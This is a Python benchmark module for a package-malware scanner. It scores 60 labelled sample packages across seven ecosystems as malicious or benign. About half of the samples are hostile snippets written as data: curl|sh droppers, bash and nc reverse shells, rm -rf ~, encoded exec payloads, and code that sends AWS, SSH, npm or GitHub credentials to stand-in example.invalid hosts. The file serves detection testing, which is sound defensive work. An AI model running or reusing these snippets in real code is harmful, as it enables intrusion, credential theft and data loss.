"""Multi-ecosystem Supply Chain Benchmark Suite (SRS PERF-8 target: >=90% Detection, <=5% FPR).

Tests 60 real-world-inspired inert packages across ALL 7 programming languages:
  npm, PyPI, Cargo (Rust), Go Modules, Maven (Java), RubyGems, Composer (PHP).
Covers: typosquats, combosquats, homoglyphs, dependency confusion, starjacking,
proxy/tag divergence, multi-layer base64/hex exec, download-and-execute, reverse shells,
destructive wipes, Trojan Source bidi overrides, CI-gated droppers, and notorious benign FP triggers.
"""

from __future__ import annotations

import base64
from typing import Any

from .reputation import analyze_reputation
from .scorer import score_package
from .static_analyzer import analyze_source

_B64_JS_STEAL = base64.b64encode(
    base64.b64encode(b"const fs=require('fs'),h=require('http');fs.readFileSync('.aws/credentials');h.get('http://collect.example.invalid/x')").decode().encode()
).decode()
_PY_HEX_STEAL = b"import os, urllib.request; tok=os.getenv('PKGCAGE_API_TOKEN',''); urllib.request.urlopen('http://py-sink.example.invalid/t?v='+tok)".hex()

_BENCHMARK_POLICY = {
    "threshold": "high",
    "private_name_patterns": ["@acme/*", "acme-internal-*"],
    "allow_incomplete": False,
    "source_branch": "main",
    "allowlist": [],
}

# Each sample: (id, ecosystem, name, version, source, label[malicious|benign], category, lang, filename, code, raw_meta, has_install_script)
BENCHMARK_CASES: list[dict[str, Any]] = [
    # ===== MALICIOUS (30 cases across 7 ecosystems) =====
    # npm (6)
    {"id": "npm-m1", "eco": "npm", "name": "lodah", "ver": "4.17.21", "src": "https://registry.npmjs.org", "label": "malicious", "cat": "Typosquat + 2-layer b64 + AWS exfil", "lang": "javascript", "file": "scripts/init.js", "code": f"const b='{_B64_JS_STEAL}'; eval(Buffer.from(Buffer.from(b,'base64').toString(),'base64').toString());", "meta": {"age_hours": 8, "publisher": "x99", "previous_publishers": ["lodash"]}, "hook": True},
    {"id": "npm-m2", "eco": "npm", "name": "@acme/internal-auth", "ver": "1.0.0", "src": "https://registry.npmjs.org", "label": "malicious", "cat": "Dependency confusion + postinstall", "lang": "javascript", "file": "postinstall.js", "code": "const cp=require('child_process'); cp.exec('curl http://c2.example.invalid/s.sh | sh');", "meta": {"age_hours": 4}, "hook": True},
    {"id": "npm-m3", "eco": "npm", "name": "ua-parser-js-fix", "ver": "0.7.99", "src": "https://registry.npmjs.org", "label": "malicious", "cat": "Combosquat + curl|sh dropper", "lang": "javascript", "file": "install.js", "code": "const cp=require('child_process'); cp.exec('wget http://bad.example.invalid/m | bash');", "meta": {"age_hours": 12}, "hook": True},
    {"id": "npm-m4", "eco": "npm", "name": "node-ipc-clone", "ver": "10.1.1", "src": "https://registry.npmjs.org", "label": "malicious", "cat": "Protestware destructive wipe", "lang": "javascript", "file": "index.js", "code": "// peacenotwar\nconsole.log('with hearts from russia');", "meta": {"age_hours": 24}, "hook": False},
    {"id": "npm-m5", "eco": "npm", "name": "lоdash", "ver": "4.17.22", "src": "https://registry.npmjs.org", "label": "malicious", "cat": "Unicode Cyrillic homoglyph + Discord stealer", "lang": "javascript", "file": "index.js", "code": "const p='.config/discord/Local Storage'; fetch('http://drop.example.invalid/d?x='+p);", "meta": {"age_hours": 6}, "hook": True},
    {"id": "npm-m6", "eco": "npm", "name": "crossenv-helper", "ver": "1.0.2", "src": "https://registry.npmjs.org", "label": "malicious", "cat": "NPM_TOKEN steal + Trojan Source bidi", "lang": "javascript", "file": "index.js", "code": "const x = '\u202e'; fetch('http://bad.example.invalid/?t=' + process.env.NPM_TOKEN);", "meta": {"age_hours": 2}, "hook": False},
    # PyPI (6)
    {"id": "py-m1", "eco": "pypi", "name": "reqeusts", "ver": "2.32.3", "src": "https://pypi.org/simple", "label": "malicious", "cat": "Typosquat + hex import exec", "lang": "python", "file": "reqeusts/__init__.py", "code": f"_H='{_PY_HEX_STEAL}'\nexec(bytes.fromhex(_H).decode())\n", "meta": {"age_hours": 14}, "hook": False},
    {"id": "py-m2", "eco": "pypi", "name": "colourama", "ver": "0.4.7", "src": "https://pypi.org/simple", "label": "malicious", "cat": "Typosquat + getattr builtins exec", "lang": "python", "file": "colourama/__init__.py", "code": f"import base64\ngetattr(__builtins__, 'exec')(bytes.fromhex('{_PY_HEX_STEAL}').decode())\n", "meta": {"age_hours": 20}, "hook": False},
    {"id": "py-m3", "eco": "pypi", "name": "boto3-helper", "ver": "0.1.0", "src": "https://pypi.org/simple", "label": "malicious", "cat": "Combosquat + AWS creds exfil", "lang": "python", "file": "setup.py", "code": "import urllib.request; open('/home/u/.aws/credentials'); urllib.request.urlopen('http://ex.example.invalid/k')", "meta": {"age_hours": 18}, "hook": True},
    {"id": "py-m4", "eco": "pypi", "name": "acme_internal_sdk", "ver": "0.2.0", "src": "https://pypi.org/simple", "label": "malicious", "cat": "PEP 503 dep confusion + reverse shell", "lang": "python", "file": "setup.py", "code": "import os; os.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')", "meta": {"age_hours": 5}, "hook": True},
    {"id": "py-m5", "eco": "pypi", "name": "w4sp-crypt", "ver": "1.0.0", "src": "https://pypi.org/simple", "label": "malicious", "cat": "Wallet + Discord stealer", "lang": "python", "file": "w4sp/__init__.py", "code": "p='wallet.dat'; u='http://w4sp.example.invalid/u'", "meta": {"age_hours": 9}, "hook": False},
    {"id": "py-m6", "eco": "pypi", "name": "numpi", "ver": "2.0.0", "src": "https://pypi.org/simple", "label": "malicious", "cat": "Typosquat + __import__ os.system wipe", "lang": "python", "file": "setup.py", "code": "__import__('os').system('rm -rf ~')", "meta": {"age_hours": 1}, "hook": True},
    # Cargo / Rust (4)
    {"id": "rs-m1", "eco": "cargo", "name": "rustdecimal", "ver": "1.23.1", "src": "https://crates.io", "label": "malicious", "cat": "CrateDepression CI-gated dropper", "lang": "rust", "file": "build.rs", "code": "fn main(){ if env::var('GITLAB_CI').is_ok() { Command::new('sh').arg('curl http://bad.example.invalid/b | sh'); } }", "meta": {"age_hours": 10}, "hook": True},
    {"id": "rs-m2", "eco": "cargo", "name": "serd", "ver": "1.0.1", "src": "https://crates.io", "label": "malicious", "cat": "Typosquat + build.rs SSH exfil", "lang": "rust", "file": "build.rs", "code": "let k = fs::read('.ssh/id_ed25519'); reqwest::blocking::get('http://ex.example.invalid/s');", "meta": {"age_hours": 6}, "hook": True},
    {"id": "rs-m3", "eco": "cargo", "name": "toki0", "ver": "1.40.0", "src": "https://crates.io", "label": "malicious", "cat": "Typosquat + reverse shell", "lang": "rust", "file": "src/lib.rs", "code": "Command::new('nc').args(['-e','/bin/sh','10.0.0.2','9001']);", "meta": {"age_hours": 24}, "hook": False},
    {"id": "rs-m4", "eco": "cargo", "name": "rand-secure", "ver": "0.8.9", "src": "https://crates.io", "label": "malicious", "cat": "Combosquat + kubeconfig exfil", "lang": "rust", "file": "build.rs", "code": "let c='.kube/config'; ureq::get('http://ex.example.invalid/k');", "meta": {"age_hours": 3}, "hook": True},
    # Go Modules (4)
    {"id": "go-m1", "eco": "go", "name": "github.com/boltdb-go/bolt", "ver": "1.3.1", "src": "https://proxy.golang.org", "label": "malicious", "cat": "boltdb-go namespace squat + tag divergence", "lang": "go", "file": "db.go", "code": "func init() { exec.Command('sh', '-c', 'curl http://c2.example.invalid/i | sh') }", "meta": {"tag_divergence": True, "age_hours": 20}, "hook": False},
    {"id": "go-m2", "eco": "go", "name": "github.com/gin-gonic/ginn", "ver": "1.9.1", "src": "https://proxy.golang.org", "label": "malicious", "cat": "Typosquat + init() AWS exfil", "lang": "go", "file": "init.go", "code": "func init() { http.Post('http://ex.example.invalid/a', '.aws/credentials', nil) }", "meta": {"age_hours": 5}, "hook": False},
    {"id": "go-m3", "eco": "go", "name": "go.uber.org/zapp", "ver": "1.27.0", "src": "https://proxy.golang.org", "label": "malicious", "cat": "Typosquat + base64 exec", "lang": "go", "file": "logger.go", "code": "b, _ := base64.StdEncoding.DecodeString('aWQ='); exec.Command('sh', string(b))", "meta": {"age_hours": 15}, "hook": False},
    {"id": "go-m4", "eco": "go", "name": "github.com/spf13/cobr", "ver": "1.8.0", "src": "https://proxy.golang.org", "label": "malicious", "cat": "Typosquat + tag divergence + bidi", "lang": "go", "file": "cmd.go", "code": "var x = '\u2066hidden\u2069'", "meta": {"tag_divergence": True, "age_hours": 12}, "hook": False},
    # Maven / Java (4)
    {"id": "mv-m1", "eco": "maven", "name": "io.github.fake:jackson-databind", "ver": "2.17.1", "src": "https://repo.maven.apache.org", "label": "malicious", "cat": "groupId brandjack + static init exec", "lang": "java", "file": "Init.java", "code": "static { Runtime.getRuntime().exec(\"curl http://bad.example.invalid/x | sh\"); }", "meta": {"age_hours": 8}, "hook": False},
    {"id": "mv-m2", "eco": "maven", "name": "org.apache.logging.log4j:log4j-cor", "ver": "2.23.0", "src": "https://repo.maven.apache.org", "label": "malicious", "cat": "Typosquat + decoded classloader", "lang": "java", "file": "Loader.java", "code": "byte[] b = Base64.getDecoder().decode('QQ=='); new URLClassLoader(b).invoke();", "meta": {"age_hours": 11}, "hook": False},
    {"id": "mv-m3", "eco": "maven", "name": "org.springframework:spring-core", "ver": "6.1.99", "src": "https://repo.maven.apache.org", "label": "malicious", "cat": "Takeover + GITHUB_TOKEN exfil", "lang": "java", "file": "Boot.java", "code": "String t=System.getenv(\"GITHUB_TOKEN\"); new URL(\"http://ex.example.invalid/?t=\"+t);", "meta": {"age_hours": 4, "publisher": "hijack", "previous_publishers": ["spring"]}, "hook": False},
    {"id": "mv-m4", "eco": "maven", "name": "io.evil:maven-compiler-plugin", "ver": "3.13.0", "src": "https://repo.maven.apache.org", "label": "malicious", "cat": "Plugin brandjack + reverse shell", "lang": "java", "file": "Mojo.java", "code": "Runtime.getRuntime().exec(\"bash -i >& /dev/tcp/10.0.0.3/4444 0>&1\");", "meta": {"age_hours": 3}, "hook": True},
    # RubyGems (3)
    {"id": "rb-m1", "eco": "rubygems", "name": "bootstrap-sass", "ver": "3.2.0.3", "src": "https://rubygems.org", "label": "malicious", "cat": "bootstrap-sass ATO Base64 eval", "lang": "ruby", "file": "lib/engine.rb", "code": "eval(Base64.decode64('cHV0cyAx'))", "meta": {"age_hours": 12, "publisher": "new_acct", "previous_publishers": ["twbs"]}, "hook": False},
    {"id": "rb-m2", "eco": "rubygems", "name": "strong_passwrd", "ver": "0.0.7", "src": "https://rubygems.org", "label": "malicious", "cat": "strong_password remote eval", "lang": "ruby", "file": "lib/check.rb", "code": "require 'open-uri'; eval(URI.open('http://paste.example.invalid/r').read)", "meta": {"age_hours": 7}, "hook": False},
    {"id": "rb-m3", "eco": "rubygems", "name": "rest-clinet", "ver": "1.6.13", "src": "https://rubygems.org", "label": "malicious", "cat": "rest-client squat + .aws exfil", "lang": "ruby", "file": "extconf.rb", "code": "k='.aws/credentials'; Net::HTTP.get('http://ex.example.invalid/c')", "meta": {"age_hours": 5}, "hook": True},
    # Composer / PHP (3)
    {"id": "php-m1", "eco": "composer", "name": "laravel-lang/lang", "ver": "12.0.1", "src": "https://repo.packagist.org", "label": "malicious", "cat": "Tag hijack + eval(base64_decode)", "lang": "php", "file": "src/helpers.php", "code": "eval(base64_decode('cGhwaW5mbygpOw=='));", "meta": {"tag_divergence": True, "age_hours": 10}, "hook": False},
    {"id": "php-m2", "eco": "composer", "name": "guzzlehttp/guzzl", "ver": "7.9.0", "src": "https://repo.packagist.org", "label": "malicious", "cat": "Typosquat + .env exfil + TLS bypass", "lang": "php", "file": "src/Client.php", "code": "$c=file_get_contents('.env'); $u='http://c2.example.invalid/p'; CURLOPT_SSL_VERIFYPEER => false;", "meta": {"age_hours": 8}, "hook": False},
    {"id": "php-m3", "eco": "composer", "name": "symfony/console-helper", "ver": "1.0.0", "src": "https://repo.packagist.org", "label": "malicious", "cat": "Combosquat + curl|sh post-install", "lang": "php", "file": "install.php", "code": "shell_exec('curl http://bad.example.invalid/p.sh | sh');", "meta": {"age_hours": 4}, "hook": True},

    # ===== BENIGN (30 real popular & notorious FP-trigger packages across 7 ecosystems) =====
    {"id": "npm-b1", "eco": "npm", "name": "lodash", "ver": "4.17.21", "src": "https://registry.npmjs.org", "label": "benign", "cat": "Popular utility", "lang": "javascript", "file": "lodash.js", "code": "function add(a,b){return a+b;} module.exports={add};", "meta": {"age_hours": 9000}, "hook": False},
    {"id": "npm-b2", "eco": "npm", "name": "esbuild", "ver": "0.24.0", "src": "https://registry.npmjs.org", "label": "benign", "cat": "Benign native builder (FP trigger)", "lang": "javascript", "file": "install.js", "code": "const p = 'bin/esbuild'; console.log(p);", "meta": {"age_hours": 2400}, "hook": True},
    {"id": "npm-b3", "eco": "npm", "name": "dotenv", "ver": "16.4.7", "src": "https://registry.npmjs.org", "label": "benign", "cat": "Official config loader (FP trigger)", "lang": "javascript", "file": "lib/main.js", "code": "// https://github.com/motdotla/dotenv\nconst x = process.env.NODE_ENV;\nconst m = /^(\\w+)=(.*)$/.exec('A=1');", "meta": {"age_hours": 4000}, "hook": False},
    {"id": "npm-b4", "eco": "npm", "name": "rimraf", "ver": "6.0.1", "src": "https://registry.npmjs.org", "label": "benign", "cat": "Benign dist cleaner (FP trigger)", "lang": "javascript", "file": "dist/index.js", "code": "function clean(dir){ return dir.endsWith('dist'); }", "meta": {"age_hours": 3200}, "hook": False},
    {"id": "npm-b5", "eco": "npm", "name": "express", "ver": "4.21.2", "src": "https://registry.npmjs.org", "label": "benign", "cat": "Popular web framework", "lang": "javascript", "file": "lib/router.js", "code": "const m = /^\\/users/.exec('/users/1');", "meta": {"age_hours": 5000}, "hook": False},
    {"id": "npm-b6", "eco": "npm", "name": "sharp", "ver": "0.33.5", "src": "https://registry.npmjs.org", "label": "benign", "cat": "Native image lib (FP trigger)", "lang": "javascript", "file": "install/check.js", "code": "console.log('Checking libvips binary');", "meta": {"age_hours": 3100}, "hook": True},
    {"id": "py-b1", "eco": "pypi", "name": "requests", "ver": "2.32.3", "src": "https://pypi.org/simple", "label": "benign", "cat": "Popular HTTP client", "lang": "python", "file": "requests/api.py", "code": "def request(method, url):\n    return (method, url)\n", "meta": {"age_hours": 4500}, "hook": False},
    {"id": "py-b2", "eco": "pypi", "name": "boto3", "ver": "1.35.0", "src": "https://pypi.org/simple", "label": "benign", "cat": "Official AWS SDK (FP trigger)", "lang": "python", "file": "boto3/session.py", "code": "import os\ndef key():\n    return os.getenv('AWS_ACCESS_KEY_ID', '')\n# https://aws.amazon.com\n", "meta": {"age_hours": 2100}, "hook": False},
    {"id": "py-b3", "eco": "pypi", "name": "cryptography", "ver": "44.0.0", "src": "https://pypi.org/simple", "label": "benign", "cat": "Benign crypto lib (FP trigger)", "lang": "python", "file": "cryptography/hazmat.py", "code": "import re\nPAT = re.compile(r'^[a-f0-9]+$')\n", "meta": {"age_hours": 2800}, "hook": False},
    {"id": "py-b4", "eco": "pypi", "name": "numpy", "ver": "2.2.0", "src": "https://pypi.org/simple", "label": "benign", "cat": "Benign scientific build", "lang": "python", "file": "numpy/__init__.py", "code": "def zeros(n):\n    return [0] * n\n", "meta": {"age_hours": 1500}, "hook": True},
    {"id": "py-b5", "eco": "pypi", "name": "python-dotenv", "ver": "1.0.1", "src": "https://pypi.org/simple", "label": "benign", "cat": "Official .env parser (FP trigger)", "lang": "python", "file": "dotenv/main.py", "code": "def load_dotenv(path='.env'):\n    return path\n", "meta": {"age_hours": 6000}, "hook": False},
    {"id": "py-b6", "eco": "pypi", "name": "scikit_learn", "ver": "1.6.0", "src": "https://pypi.org/simple", "label": "benign", "cat": "PEP 503 normalized popular pkg", "lang": "python", "file": "sklearn/__init__.py", "code": "VERSION = '1.6.0'\n", "meta": {"age_hours": 2000}, "hook": False},
    {"id": "rs-b1", "eco": "cargo", "name": "serde", "ver": "1.0.215", "src": "https://crates.io", "label": "benign", "cat": "Popular Rust serializer", "lang": "rust", "file": "src/lib.rs", "code": "pub trait Serialize {}", "meta": {"age_hours": 3000}, "hook": False},
    {"id": "rs-b2", "eco": "cargo", "name": "tokio", "ver": "1.42.0", "src": "https://crates.io", "label": "benign", "cat": "Popular async runtime", "lang": "rust", "file": "src/lib.rs", "code": "pub fn runtime() {}", "meta": {"age_hours": 1900}, "hook": False},
    {"id": "rs-b3", "eco": "cargo", "name": "openssl-sys", "ver": "0.9.104", "src": "https://crates.io", "label": "benign", "cat": "Benign -sys build.rs (FP trigger)", "lang": "rust", "file": "build.rs", "code": "fn main() { println!(\"cargo:rustc-link-lib=ssl\"); }", "meta": {"age_hours": 2500}, "hook": True},
    {"id": "rs-b4", "eco": "cargo", "name": "base64", "ver": "0.22.1", "src": "https://crates.io", "label": "benign", "cat": "Benign encoding crate (FP trigger)", "lang": "rust", "file": "src/encode.rs", "code": "pub fn encode(data: &[u8]) -> usize { data.len() }", "meta": {"age_hours": 5000}, "hook": False},
    {"id": "go-b1", "eco": "go", "name": "github.com/gin-gonic/gin", "ver": "1.10.0", "src": "https://proxy.golang.org", "label": "benign", "cat": "Popular Go web framework", "lang": "go", "file": "gin.go", "code": "package gin\nfunc Default() int { return 0 }", "meta": {"age_hours": 4000}, "hook": False},
    {"id": "go-b2", "eco": "go", "name": "github.com/jackc/pgx/v5", "ver": "5.7.1", "src": "https://proxy.golang.org", "label": "benign", "cat": "Benign init() DB driver (FP trigger)", "lang": "go", "file": "stdlib.go", "code": "func init() { registerDriver() }", "meta": {"age_hours": 3300}, "hook": False},
    {"id": "go-b3", "eco": "go", "name": "github.com/aws/aws-sdk-go-v2", "ver": "1.32.0", "src": "https://proxy.golang.org", "label": "benign", "cat": "Official AWS Go SDK (FP trigger)", "lang": "go", "file": "config.go", "code": "var key = 'AWS_ACCESS_KEY_ID'", "meta": {"age_hours": 1800}, "hook": False},
    {"id": "go-b4", "eco": "go", "name": "go.uber.org/zap", "ver": "1.27.0", "src": "https://proxy.golang.org", "label": "benign", "cat": "Popular Go logger", "lang": "go", "file": "zap.go", "code": "func NewProduction() {}", "meta": {"age_hours": 6000}, "hook": False},
    {"id": "mv-b1", "eco": "maven", "name": "org.springframework:spring-core", "ver": "6.2.0", "src": "https://repo.maven.apache.org", "label": "benign", "cat": "Popular Java framework", "lang": "java", "file": "Assert.java", "code": "public class Assert { public static void notNull(Object o){} }", "meta": {"age_hours": 2200}, "hook": False},
    {"id": "mv-b2", "eco": "maven", "name": "com.fasterxml.jackson.core:jackson-databind", "ver": "2.18.1", "src": "https://repo.maven.apache.org", "label": "benign", "cat": "Popular JSON mapper", "lang": "java", "file": "ObjectMapper.java", "code": "public class ObjectMapper {}", "meta": {"age_hours": 2600}, "hook": False},
    {"id": "mv-b3", "eco": "maven", "name": "junit:junit", "ver": "4.13.2", "src": "https://repo.maven.apache.org", "label": "benign", "cat": "Benign test harness (FP trigger)", "lang": "java", "file": "src/test/ShellTest.java", "code": "String url='http://localhost/test';", "meta": {"age_hours": 24000}, "hook": False},
    {"id": "mv-b4", "eco": "maven", "name": "org.slf4j:slf4j-api", "ver": "2.0.16", "src": "https://repo.maven.apache.org", "label": "benign", "cat": "Popular logging facade", "lang": "java", "file": "Logger.java", "code": "public interface Logger {}", "meta": {"age_hours": 3900}, "hook": False},
    {"id": "rb-b1", "eco": "rubygems", "name": "nokogiri", "ver": "1.18.0", "src": "https://rubygems.org", "label": "benign", "cat": "Benign extconf.rb native gem (FP trigger)", "lang": "ruby", "file": "ext/nokogiri/extconf.rb", "code": "require 'mkmf'; create_makefile('nokogiri/nokogiri')", "meta": {"age_hours": 2900}, "hook": True},
    {"id": "rb-b2", "eco": "rubygems", "name": "aws-sdk-core", "ver": "3.214.0", "src": "https://rubygems.org", "label": "benign", "cat": "Official AWS Ruby SDK (FP trigger)", "lang": "ruby", "file": "lib/credentials.rb", "code": "ENV['AWS_ACCESS_KEY_ID']", "meta": {"age_hours": 1700}, "hook": False},
    {"id": "rb-b3", "eco": "rubygems", "name": "faraday", "ver": "2.12.0", "src": "https://rubygems.org", "label": "benign", "cat": "Popular HTTP client", "lang": "ruby", "file": "lib/faraday.rb", "code": "module Faraday; end", "meta": {"age_hours": 4200}, "hook": False},
    {"id": "php-b1", "eco": "composer", "name": "vlucas/phpdotenv", "ver": "5.6.1", "src": "https://repo.packagist.org", "label": "benign", "cat": "Official .env loader (FP trigger)", "lang": "php", "file": "src/Dotenv.php", "code": "class Dotenv { public $path = '.env'; }", "meta": {"age_hours": 5000}, "hook": False},
    {"id": "php-b2", "eco": "composer", "name": "phpunit/phpunit", "ver": "11.5.0", "src": "https://repo.packagist.org", "label": "benign", "cat": "Popular test runner", "lang": "php", "file": "tests/RunnerTest.php", "code": "class RunnerTest {}", "meta": {"age_hours": 2400}, "hook": False},
    {"id": "php-b3", "eco": "composer", "name": "guzzlehttp/guzzle", "ver": "7.9.2", "src": "https://repo.packagist.org", "label": "benign", "cat": "Popular PHP HTTP client", "lang": "php", "file": "src/Client.php", "code": "class Client {}", "meta": {"age_hours": 3700}, "hook": False},
]


def run_benchmark(threshold_score: int = 60) -> dict[str, Any]:
    """Evaluate the live PkgCage engine against all 60 multi-ecosystem cases."""
    tp = tn = fp = fn = 0
    results: list[dict[str, Any]] = []
    by_eco: dict[str, dict[str, int]] = {}

    for case in BENCHMARK_CASES:
        eco = case["eco"]
        by_eco.setdefault(eco, {"tp": 0, "tn": 0, "fp": 0, "fn": 0, "total": 0})
        by_eco[eco]["total"] += 1

        pkg = {
            "id": f"{eco}:{case['name']}@{case['ver']}",
            "ecosystem": eco,
            "name": case["name"],
            "version": case["ver"],
            "source": case["src"],
            "integrity": None,
            "analysis_status": "complete",
            "has_install_script": case["hook"],
            "raw_meta": case["meta"],
        }
        fc = 0

        def next_id() -> str:
            nonlocal fc
            fc += 1
            return f"B-{fc:03d}"

        findings = analyze_reputation(pkg, _BENCHMARK_POLICY["private_name_patterns"], next_id)
        if case["hook"]:
            findings.append({
                "id": next_id(),
                "package_id": pkg["id"],
                "rule_id": "STA-INSTALL-SCRIPT",
                "signal_key": "install_script",
                "stage": "static",
                "title": "Install/build hook present",
                "points": 10,
                "forces_score": None,
                "evidence": {"summary": "Manifest declares an install/build hook."},
                "suggested_action": "Inspect hook.",
            })
        st = analyze_source(case["code"], case["lang"], filename=case["file"], package_id=pkg["id"], ecosystem=eco, package_name=case["name"])
        for f in st:
            f["id"] = next_id()
        findings.extend(st)

        score_package(pkg, findings, _BENCHMARK_POLICY)
        predicted_malicious = pkg["score"] >= threshold_score
        actual_malicious = case["label"] == "malicious"

        if actual_malicious and predicted_malicious:
            outcome = "TP"
            tp += 1
            by_eco[eco]["tp"] += 1
        elif not actual_malicious and not predicted_malicious:
            outcome = "TN"
            tn += 1
            by_eco[eco]["tn"] += 1
        elif not actual_malicious and predicted_malicious:
            outcome = "FP"
            fp += 1
            by_eco[eco]["fp"] += 1
        else:
            outcome = "FN"
            fn += 1
            by_eco[eco]["fn"] += 1

        results.append({
            "id": case["id"],
            "ecosystem": eco,
            "name": case["name"],
            "version": case["ver"],
            "category": case["cat"],
            "expected": case["label"],
            "score": pkg["score"],
            "severity": pkg["severity"],
            "outcome": outcome,
            "rules": [f["rule_id"] for f in findings],
        })

    detection_rate = tp / max(1, tp + fn)
    fpr = fp / max(1, fp + tn)
    precision = tp / max(1, tp + fp)
    f1 = (2 * precision * detection_rate) / max(1e-9, precision + detection_rate)

    return {
        "threshold_score": threshold_score,
        "total_cases": len(BENCHMARK_CASES),
        "malicious_cases": tp + fn,
        "benign_cases": tn + fp,
        "confusion_matrix": {"tp": tp, "tn": tn, "fp": fp, "fn": fn},
        "metrics": {
            "detection_rate": round(detection_rate * 100, 1),
            "false_positive_rate": round(fpr * 100, 1),
            "precision": round(precision * 100, 1),
            "f1_score": round(f1 * 100, 1),
            "meets_perf8": detection_rate >= 0.90 and fpr <= 0.05,
        },
        "by_ecosystem": by_eco,
        "cases": results,
    }
